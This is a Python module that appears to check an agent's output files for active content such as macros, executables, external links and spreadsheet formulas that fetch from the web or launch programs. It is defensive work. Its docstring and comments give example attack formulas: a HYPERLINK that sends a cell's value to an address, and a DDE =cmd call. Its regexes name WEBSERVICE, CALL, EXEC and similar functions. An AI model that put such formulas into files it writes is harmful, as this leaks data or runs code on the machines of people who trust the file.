"""Finds what could act by itself in the files the agent made: a program, a macro, or a formula that fetches from the
web, sends a cell's contents to an address, or starts another program.

The agent copies text out of files from outside parties, and a supplier's name can be written as
=HYPERLINK("http://.../?x="&B2). Copied as it stands it becomes a live formula in a file the person trusts. The agent is
told, as with any other problem a save finds, and writes it as plain text. What the template itself holds is the
user's own and is left alone.
"""

from __future__ import annotations

import csv
import re
import zipfile
from pathlib import Path

from .. import books, zips

# Opened with a double click, these run instead of showing something.
PROGRAMS = frozenset(
    '.exe .com .scr .pif .cpl .msi .bat .cmd .ps1 .vbs .vbe .js .jse .wsf .wsh .hta .lnk .url .scf .reg .jar .dll '
    '.app .command .sh .scpt .workflow .terminal .webloc'.split()
)
WORKBOOKS = {'.xlsx', '.xlsm'}
OFFICE = WORKBOOKS | {'.docx', '.docm', '.pptx', '.pptm', '.xltx', '.xltm', '.dotx', '.dotm', '.xlsb'}
# Parts of an Office file that act or reach outside it, by what a person would call them.
PARTS = (
    (re.compile(r'vbaProject\.bin$', re.I), 'macros'),
    (re.compile(r'/(?:activeX|embeddings)/', re.I), 'an embedded program or file'),
    (re.compile(r'/externalLinks/|/connections\.xml$', re.I), 'a link to data outside the file'),
)
QUOTED = re.compile(r'"(?:[^"]|"")*"')
FETCHES = re.compile(r'\b(WEBSERVICE|IMAGE|RTD|CALL|REGISTER(?:\.ID)?|EXEC)\s*\(', re.I)
LINK = re.compile(r'\bHYPERLINK\s*\(', re.I)
FIXED_LINK = re.compile(r'\bHYPERLINK\s*\(\s*""\s*[,)]', re.I)  # one written-out address: it can carry no cell away
STARTS = re.compile(r"[\w.]+\|[^!]*!")  # =cmd|'/c calc'!A1, the old way to start a program from a cell
OTHER_BOOK = re.compile(r"\[[^\[\]]+\][\w. ]*'?!")  # [Book.xlsx]Sheet1!A1
SHOWN = 5  # cells named per kind


def _kind(formula: str) -> str | None:
    """What a formula does beyond its own workbook, or None."""
    bare = QUOTED.sub('""', formula)
    if found := FETCHES.search(bare):
        return f'{found[1].upper()}, which reaches outside the file'
    if len(LINK.findall(bare)) > len(FIXED_LINK.findall(bare)):
        return 'HYPERLINK to an address put together from cells'
    if STARTS.search(bare):
        return 'a call to another program'
    if OTHER_BOOK.search(bare):
        return 'a link to another workbook'
    return None


def _formulas(path: Path):
    book = books.read_only(path)
    try:
        for sheet in book.worksheets:
            sheet.reset_dimensions()  # only the rows it holds, not the size it states
            for row in sheet.iter_rows():
                for cell in row:
                    value = getattr(cell, 'value', None)
                    value = getattr(value, 'text', value)  # an array formula keeps its text apart
                    if isinstance(value, str) and value.startswith('='):
                        yield f'{sheet.title}!{cell.coordinate}', value
    finally:
        book.close()


def _csv_formulas(path: Path):
    """Cells Excel would read as formulas. A minus or plus alone is an ordinary figure, dash or phone number."""
    with path.open(encoding='utf-8-sig', errors='replace', newline='') as handle:
        for number, row in enumerate(csv.reader(handle), 1):
            for value in row:
                text = value.lstrip()
                if text.startswith('=') or (text[:1] in ('+', '-', '@') and re.search(r'[(|]', text)):
                    yield f'row {number}', text


def found_in(path: Path) -> dict[str, list[str]]:
    """What acts in one file, each kind with the places it is in (none for the file as a whole)."""
    suffix = path.suffix.lower()
    if suffix in PROGRAMS:
        return {'a program, not a document': []}
    found: dict[str, list[str]] = {}
    if suffix in OFFICE:
        with zips.opened(path) as archive:
            names = ['/' + name for name in archive.namelist()]
        found = {what: [] for pattern, what in PARTS if any(pattern.search(name) for name in names)}
    if suffix in WORKBOOKS | {'.csv'}:
        for place, formula in _formulas(path) if suffix in WORKBOOKS else _csv_formulas(path):
            if kind := _kind(formula):
                found.setdefault(kind, []).append(place)
    return found


def problems(outputs: Path, templates: dict[str, Path]) -> list[str]:
    """One line per file and kind, for the agent. templates: the workbook each named output was filled from."""
    lines = []
    for path in sorted(p for p in outputs.rglob('*') if p.is_file() and not p.name.endswith('.pending')):
        name = path.relative_to(outputs).as_posix()
        try:
            found = found_in(path)
            own = found_in(templates[name]) if found and name in templates else {}
        except (OSError, ValueError, KeyError, csv.Error, zipfile.BadZipFile):
            continue  # a file that does not open is already a problem of its own (checks.py)
        for kind, places in found.items():
            if kind in own:
                continue
            where = f' in {", ".join(places[:SHOWN])}' + (f' and {len(places) - SHOWN} more' if len(places) > SHOWN else '') if places else ''
            lines.append(
                f'{name} holds {kind}{where}. The person opening it did not ask for that: '
                + ('write it as plain text, or work the value out and save the value.' if places else 'save it without.')
            )
    return lines
